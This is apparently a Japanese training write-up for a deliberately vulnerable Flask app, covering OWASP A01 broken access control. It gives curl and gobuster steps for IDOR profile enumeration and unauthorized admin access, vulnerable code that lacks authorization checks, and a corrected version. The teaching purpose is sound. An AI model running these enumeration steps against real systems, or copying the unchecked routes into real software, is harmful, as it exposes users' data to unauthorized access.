# A01: Broken Access Control（アクセス制御の不備）

## 概要
- **OWASP参照**: https://owasp.org/Top10/A01_2021-Broken_Access_Control/
- **CWE**: CWE-284 (Improper Access Control), CWE-639 (IDOR)
- **リスクレベル**: Critical

## 脆弱性の場所

### 1. IDOR — 社員プロフィール
- **ファイル**: `blueprints/profile.py` — `view()`, `edit()`
- **grepパターン**: `grep -n "def view\|def edit" blueprints/profile.py`

### 2. 管理画面への不正アクセス
- **ファイル**: `blueprints/admin.py` — 全ルート
- **grepパターン**: `grep -n "admin_bp.route" blueprints/admin.py`

### 3. ファイルダウンロードIDOR
- **ファイル**: `blueprints/files.py` — `download()`

## ホワイトボックス分析

`profile.py` の `view()` 関数ではURLパラメータ `user_id` をそのまま使用し、ログインユーザーとの照合を行っていない。`admin.py` にはBlueprintレベルの認可チェック（`before_request`等）が一切ない。`files.py` では `file_id` パラメータで任意のファイルを取得可能。

## ブラックボックステスト

### 使用ツール
- Burp Suite Intruder, curl, gobuster

### 攻撃手順

#### IDOR（プロフィール）
```bash
for i in $(seq 1 10); do
  curl -s -b "session=<cookie>" http://target:5000/profile/$i | grep "full_name"
done
```

#### 管理画面への不正アクセス
```bash
gobuster dir -u http://target:5000 -w /usr/share/wordlists/dirb/common.txt
curl -b "session=<user-cookie>" http://target:5000/admin/
curl -b "session=<user-cookie>" http://target:5000/admin/config
```

## 脆弱なコード

```python
@profile_bp.route('/<int:user_id>')
def view(user_id):
    user = query_db("SELECT * FROM users WHERE id = %s", (user_id,), one=True)
    return render_template('profile/view.html', profile_user=user)

@admin_bp.route('/')
def dashboard():
    # session['role'] == 'admin' の確認がない
    ...
```

## 修正済みコード

```python
@profile_bp.route('/<int:user_id>')
def view(user_id):
    if 'user_id' not in session:
        return redirect(url_for('auth.login'))
    if session['user_id'] != user_id and session.get('role') != 'admin':
        abort(403)
    ...

@admin_bp.before_request
def require_admin():
    if session.get('role') != 'admin':
        abort(403)
```

## セキュリティ原則
- **最小権限の原則**: 必要最小限のアクセス権のみ付与
- **認可チェックの一元化**: Blueprint `before_request` フックを使用
- **サーバーサイド検証**: UI制御だけでなくサーバー側で必ず検証
